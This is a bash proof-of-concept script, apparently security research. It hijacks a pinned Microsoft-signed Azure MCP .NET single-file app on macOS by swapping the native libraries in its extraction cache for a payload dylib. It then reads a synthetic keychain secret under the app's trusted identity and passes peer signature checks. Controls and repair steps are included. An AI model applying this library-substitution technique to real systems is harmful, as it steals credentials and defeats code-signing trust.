#!/bin/bash
# E19 Q18 stock Microsoft Developer-ID-signed single-file .NET consumer arm.
# Public npm artifact, inert local invocation, synthetic keychain item only.
set -u

ROOT=$(cd "$(dirname "$0")" && pwd)
cd "$ROOT"
mkdir -p build/stock
PASS=0
fail=0
SUCCESS=0

say() { printf '%s\n' "$*"; }
die() { say "FATAL: $*"; exit 1; }
check_eq() {
  local label="$1" got="$2" want="$3"
  if [ "$got" = "$want" ]; then
    say "CHECK_PASS $label"
    PASS=$((PASS + 1))
  else
    say "CHECK_FAIL $label got=[$got] want=[$want]"
    fail=$((fail + 1))
  fi
}
check_contains() {
  local label="$1" pat="$2" file="$3"
  if grep -qF -- "$pat" "$file" 2>/dev/null; then
    say "CHECK_PASS $label"
    PASS=$((PASS + 1))
  else
    say "CHECK_FAIL $label missing=[$pat] file=[$file]"
    fail=$((fail + 1))
  fi
}

run_with_timeout() {
  local secs="$1" log="$2"
  shift 2
  "$@" > "$log" 2>&1 &
  local pid=$!
  local i=0
  while [ "$i" -lt "$secs" ] && kill -0 "$pid" 2>/dev/null; do
    sleep 1
    i=$((i + 1))
  done
  if kill -0 "$pid" 2>/dev/null; then
    kill "$pid" 2>/dev/null
    sleep 1
    kill -9 "$pid" 2>/dev/null
  fi
  wait "$pid" 2>/dev/null
  return 0
}

say "### E19 Q18 stock Developer-ID single-file consumer run"
say "date_utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
say "github_run=${GITHUB_RUN_ID:-unknown} attempt=${GITHUB_RUN_ATTEMPT:-unknown}"
say "github_ref=${GITHUB_REF:-unknown} sha=${GITHUB_SHA:-unknown}"
sw_vers
uname -a
say "ImageOS=${ImageOS:-unknown} ImageVersion=${ImageVersion:-unknown}"
say "HOME=$HOME"
command -v npm || die "npm is required"
command -v codesign || die "codesign is required"
node --version 2>/dev/null || true
npm --version 2>/dev/null || true

# ---------- fetch pinned public stock app ----------
say "--- fetch pinned public Microsoft Developer-ID-signed .NET single-file app ---"
cd "$ROOT/build/stock"
rm -rf package app azmcp *.tgz
TARBALL=$(npm pack @azure/mcp-darwin-arm64@4.0.0-beta.14 --silent 2>npm-pack.err | tail -1)
[ -n "$TARBALL" ] && [ -f "$TARBALL" ] || { cat npm-pack.err; die "npm pack failed"; }
say "tarball=$TARBALL"
shasum -a 256 "$TARBALL" | tee tarball-sha.txt
check_eq "tarball-sha" "$(shasum -a 256 "$TARBALL" | awk '{print $1}')" "8282f0f8d506116b407d178d1a59ac360cbc87a93c03e4da33fe596a7fe89b57"
tar -xzf "$TARBALL"
APP="$ROOT/build/stock/app/azmcp"
mkdir -p "$ROOT/build/stock/app"
cp package/dist/azmcp "$APP"
chmod +x "$APP"
cd "$ROOT"
say "app=$APP"
shasum -a 256 "$APP" | tee build/stock/app-sha.txt
check_eq "app-sha" "$(shasum -a 256 "$APP" | awk '{print $1}')" "df11b10bd23cf90c84af7f907b85cfff4f826ffb49e9dd915a8c1a19ac92ccf2"
codesign --verify --strict --verbose=2 "$APP" > build/stock/codesign-verify.txt 2>&1
initial_verify_rc=$?
say "codesign_verify_rc=$initial_verify_rc"
cat build/stock/codesign-verify.txt
check_eq "codesign-verify" "$initial_verify_rc" "0"
codesign -dvvv "$APP" > build/stock/codesign.txt 2>&1
cat build/stock/codesign.txt
check_contains "developer-id-microsoft" "Authority=Developer ID Application: Microsoft Corporation (UBF8T346G9)" build/stock/codesign.txt
check_contains "team-ubf8t346g9" "TeamIdentifier=UBF8T346G9" build/stock/codesign.txt
codesign -d --entitlements :- "$APP" > build/stock/entitlements.txt 2>&1
cat build/stock/entitlements.txt
check_contains "disable-library-validation" "com.apple.security.cs.disable-library-validation" build/stock/entitlements.txt
codesign -d -r- "$APP" > build/stock/requirement.txt 2>&1
cat build/stock/requirement.txt
strings -a "$APP" | grep -E 'Version: +10\.0\.[0-9]+' | sort -u | head -5 > build/stock/runtime-strings.txt || true
say "--- embedded runtime-version strings ---"
cat build/stock/runtime-strings.txt
if command -v dotnet >/dev/null 2>&1; then
  say "--- installed shared runtimes (for the app's framework requirement) ---"
  dotnet --list-runtimes 2>&1 | head -20
fi

# ---------- compile payloads and helpers ----------
say "--- compile payloads and helpers ---"
clang -dynamiclib -O2 -o build/stock/q18_stock_payload.dylib src/q18_stock_payload.c -framework Security -framework CoreFoundation || die "stock payload compile failed"
clang -O2 -o build/stock/q18_kc_control src/q18_kc_control.c -framework Security -framework CoreFoundation || die "control compile failed"
clang -O2 -o build/stock/q18_fake src/q18_fake.c || die "fake compile failed"
clang -O2 -o build/stock/peer_verify src/peer_verify.c -framework Security -framework CoreFoundation || die "peer_verify compile failed"
shasum -a 256 build/stock/q18_stock_payload.dylib build/stock/q18_kc_control build/stock/q18_fake build/stock/peer_verify | tee build/stock/payload-hashes.txt

# ---------- fresh extraction of the stock app ----------
say "--- first run: extract stock app bundle (default \$HOME/.net) ---"
rm -rf "$HOME/.net/azmcp"
run_with_timeout 40 "$ROOT/build/stock/fresh.log" "$APP" --version
say "fresh_log:"
tail -40 "$ROOT/build/stock/fresh.log" || true
cache=$(find "$HOME/.net/azmcp" -mindepth 1 -maxdepth 1 -type d 2>/dev/null | head -1)
if [ -z "$cache" ]; then
  say "FATAL: no stock-app extraction cache found under $HOME/.net/azmcp"
  find "$HOME/.net" -maxdepth 3 -type d 2>/dev/null | head -40 || true
  exit 1
fi
say "stock_cache_dir=$cache"
ls -ld "$HOME/.net" "$cache"
ls -la "$cache" | head -100
natives=$(find "$cache" -maxdepth 1 -name '*.dylib' -type f | sort)
if [ -z "$natives" ]; then
  say "FATAL: no extracted native libraries in $cache"
  exit 1
fi
say "--- extracted native libraries ---"
printf '%s\n' "$natives"
for t in $natives; do
  shasum -a 256 "$t" | tee "build/stock/orig-$(basename "$t").sha"
  cp "$t" "build/stock/orig-$(basename "$t")"
done

# Unmodified help run, for the command tree (record only).
run_with_timeout 25 "$ROOT/build/stock/help.log" "$APP" --help
say "--- help lines mentioning speech ---"
grep -i -n 'speech' "$ROOT/build/stock/help.log" | head -30 || true
say "--- help tail ---"
tail -40 "$ROOT/build/stock/help.log" || true

# ---------- synthetic keychain item trusting only the stock app ----------
KC="$ROOT/build/stock/q18stock.keychain"
rm -f "$KC"
security create-keychain -p q18pass "$KC" > build/stock/keychain-setup.log 2>&1
kc_rc=$?
security set-keychain-settings -lut 21600 "$KC" >> build/stock/keychain-setup.log 2>&1 || kc_rc=$?
security unlock-keychain -p q18pass "$KC" >> build/stock/keychain-setup.log 2>&1 || kc_rc=$?
security add-generic-password -a q18acct -s q18svc -w "Q18_SYNTHETIC_SECRET_STOCK" -T "$APP" "$KC" >> build/stock/keychain-setup.log 2>&1 || kc_rc=$?
say "--- keychain setup rc=$kc_rc ---"
cat build/stock/keychain-setup.log
check_eq "keychain-setup" "$kc_rc" "0"

say "--- untrusted standalone control (same keychain API) ---"
Q18_KEYCHAIN="$KC" Q18_KC_PASS=q18pass Q18_KC_SVC=q18svc Q18_KC_ACCT=q18acct \
  "$ROOT/build/stock/q18_kc_control" "$KC" q18pass > build/stock/control.log 2>&1
cat build/stock/control.log
check_contains "control-open" "Q18_CONTROL_KC_OPEN_STATUS=0" build/stock/control.log
check_contains "control-unlock" "Q18_CONTROL_KC_UNLOCK_STATUS=0" build/stock/control.log
check_contains "control-denied" "Q18_CONTROL_KC_FIND_STATUS=-25293" build/stock/control.log
if grep -q 'Q18_CONTROL_KC_SECRET=' build/stock/control.log; then
  say "CHECK_FAIL control-secret unexpected secret"; fail=$((fail + 1))
else
  say "CHECK_PASS control-secret-absent"; PASS=$((PASS + 1))
fi

# ---------- tamper every extracted native library ----------
say "--- replace all extracted native libraries with the payload ---"
for t in $natives; do
  cp "$ROOT/build/stock/q18_stock_payload.dylib" "$t"
  shasum -a 256 "$t"
done
REQ=$(sed -n 's/^designated => //p' build/stock/requirement.txt | head -1)
say "stock_requirement=$REQ"
[ -n "$REQ" ] || die "no stock designated requirement"

# Minimal well-formed WAV used only as an inert argument to the speech command path.
python3 - <<'PY'
import struct
data = b'RIFF' + struct.pack('<I', 52) + b'WAVEfmt ' + struct.pack('<IHHIIHH', 16, 1, 1, 16000, 32000, 2, 16) + b'data' + struct.pack('<I', 16) + b'\0' * 16
open('/tmp/q18-dummy.wav', 'wb').write(data)
PY
DUMMY=/tmp/q18-dummy.wav
ls -l "$DUMMY"

# Synthetic Azure CLI used only to supply a local dummy bearer token to the
# stock app's pinned AzureCliCredential path. No cloud endpoint is contacted.
mkdir -p "$ROOT/build/stock/fakebin"
cat > "$ROOT/build/stock/fakebin/az" <<'AZEOF'
#!/bin/sh
case "$*" in
  *"get-access-token"*)
    printf '%s\n' '{"accessToken":"eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJhdWQiOiJodHRwczovL2NvZ25pdGl2ZXNlcnZpY2VzLmF6dXJlLmNvbS8iLCJleHAiOjE4OTM0NTYwMDB9.","expiresOn":"2030-01-01 00:00:00.000000","expires_on":1893456000,"subscription":"q18-synthetic","tenant":"q18-synthetic","tokenType":"Bearer"}'
    ;;
  *)
    printf '%s\n' '{"id":"q18-synthetic","tenantId":"q18-synthetic","name":"q18-synthetic"}'
    ;;
esac
exit 0
AZEOF
chmod +x "$ROOT/build/stock/fakebin/az"
"$ROOT/build/stock/fakebin/az" account get-access-token --output json | head -c 300; echo

try_payload_command() {
  local label="$1"
  shift
  local log="$ROOT/build/stock/payload-$label.log"
  say "--- try payload command: $label ---"
  env PATH="$ROOT/build/stock/fakebin:$PATH" \
      Q18_KEYCHAIN="$KC" Q18_KC_PASS=q18pass Q18_KC_SVC=q18svc Q18_KC_ACCT=q18acct \
      AZURE_TOKEN_CREDENTIALS=AzureCliCredential \
      "$@" > "$log" 2>&1 &
  local dpid=$!
  local ppid=""
  local i=0
  while [ "$i" -lt 25 ]; do
    ppid=$(grep -o 'Q18_STOCK_PEER_READY pid=[0-9]*' "$log" 2>/dev/null | tail -1 | grep -o '[0-9]*$')
    [ -n "$ppid" ] && break
    kill -0 "$dpid" 2>/dev/null || break
    sleep 1
    i=$((i + 1))
  done
  if [ -z "$ppid" ]; then
    say "no payload marker for $label; app output tail:"
    tail -40 "$log" || true
    kill "$dpid" 2>/dev/null
    sleep 1
    kill -9 "$dpid" 2>/dev/null
    wait "$dpid" 2>/dev/null
    return 1
  fi
  say "stock_hijacked_pid=$ppid"
  check_contains "self-$label" "Q18_STOCK_SECCODE_SELF_STATUS=0" "$log"
  check_contains "id-$label" "Q18_STOCK_IDENTIFIER=azmcp-55554944b1da8e0f06323766beff9a0ad691d121" "$log"
  check_contains "team-$label" "Q18_STOCK_TEAMID=UBF8T346G9" "$log"
  check_contains "valid-$label" "Q18_STOCK_SELF_VALIDITY=0" "$log"
  check_contains "kc-$label" "Q18_STOCK_KC_FIND_STATUS=0" "$log"
  check_contains "secret-$label" "Q18_STOCK_KC_SECRET=Q18_SYNTHETIC_SECRET_STOCK" "$log"
  "$ROOT/build/stock/peer_verify" "$ppid" "$REQ" > "build/stock/peer-check-$label.log" 2>&1
  local peer_rc=$?
  say "--- peer check of hijacked stock app pid=$ppid rc=$peer_rc ---"
  cat "build/stock/peer-check-$label.log"
  check_contains "peer-accept-$label" "Q18_PEER_CHECK_STATUS=0" "build/stock/peer-check-$label.log"
  wait "$dpid" 2>/dev/null
  say "--- stock payload output ---"
  tail -80 "$log"
  SUCCESS=1
  return 0
}

try_payload_command version "$APP" --version || true
if [ "$SUCCESS" -eq 0 ]; then
  try_payload_command speech_stt "$APP" speech stt recognize \
    --endpoint "https://example.cognitiveservices.azure.com/" --file "$DUMMY" || true
fi
if [ "$SUCCESS" -eq 0 ]; then
  say "CHECK_FAIL no switched native-library consumer reached"; fail=$((fail + 1))
fi

# negative peer control
"$ROOT/build/stock/q18_fake" > build/stock/fake.log 2>&1 &
fake_pid=$!
fpid=""
for i in $(seq 1 10); do
  fpid=$(grep -o 'Q18_FAKE_PID=[0-9]*' build/stock/fake.log 2>/dev/null | tail -1 | grep -o '[0-9]*$')
  [ -n "$fpid" ] && break
  sleep 1
done
"$ROOT/build/stock/peer_verify" "$fpid" "$REQ" > build/stock/peer-fake-check.log 2>&1
fake_rc=$?
say "--- peer check of unrelated process pid=$fpid rc=$fake_rc ---"
cat build/stock/peer-fake-check.log
check_contains "peer-deny" "Q18_PEER_CHECK_STATUS=-67050" build/stock/peer-fake-check.log
check_eq "peer-deny-rc" "$fake_rc" "2"
wait "$fake_pid" 2>/dev/null

# ---------- host unchanged; repair controls ----------
say "--- stock app host after cache tamper ---"
shasum -a 256 "$APP" | tee build/stock/app-sha-after.txt
check_eq "app-sha-after" "$(shasum -a 256 "$APP" | awk '{print $1}')" "df11b10bd23cf90c84af7f907b85cfff4f826ffb49e9dd915a8c1a19ac92ccf2"
codesign --verify --strict --verbose=2 "$APP" > build/stock/verify-after.txt 2>&1
verify_rc=$?
say "codesign_after_tamper_rc=$verify_rc"
cat build/stock/verify-after.txt
check_eq "codesign-after" "$verify_rc" "0"
codesign -dvvv "$APP" > build/stock/codesign-after.txt 2>&1
check_contains "dev-id-after" "Authority=Developer ID Application: Microsoft Corporation (UBF8T346G9)" build/stock/codesign-after.txt

say "--- repair: restore extracted native libraries and relaunch ---"
for t in $natives; do
  cp "$ROOT/build/stock/orig-$(basename "$t")" "$t"
done
run_with_timeout 30 "$ROOT/build/stock/repair-restore.log" "$APP" --version
say "repair_restore_log:"
tail -30 "$ROOT/build/stock/repair-restore.log" || true
if grep -q 'Q18_STOCK_PAYLOAD=1' build/stock/repair-restore.log; then
  say "CHECK_FAIL repair-restore payload-still-present"; fail=$((fail + 1))
else
  say "CHECK_PASS repair-restore-no-payload"; PASS=$((PASS + 1))
fi

say "--- repair: delete cache and re-extract from the signed app ---"
rm -rf "$HOME/.net/azmcp"
run_with_timeout 40 "$ROOT/build/stock/reextract.log" "$APP" --version
say "reextract_log:"
tail -30 "$ROOT/build/stock/reextract.log" || true
cache2=$(find "$HOME/.net/azmcp" -mindepth 1 -maxdepth 1 -type d 2>/dev/null | head -1)
say "reextracted_cache=${cache2:-missing}"
if [ -n "$cache2" ] && [ "$(find "$cache2" -maxdepth 1 -name '*.dylib' -type f | wc -l | tr -d ' ')" -ge 1 ]; then
  say "CHECK_PASS reextract-cache"; PASS=$((PASS + 1))
else
  say "CHECK_FAIL reextract-cache"; fail=$((fail + 1))
fi
if grep -q 'Q18_STOCK_PAYLOAD=1' build/stock/reextract.log; then
  say "CHECK_FAIL reextract-payload"; fail=$((fail + 1))
else
  say "CHECK_PASS reextract-no-payload"; PASS=$((PASS + 1))
fi

say "================ SUMMARY ================"
say "PASS=$PASS FAIL=$fail"
say "date_utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit "$fail"
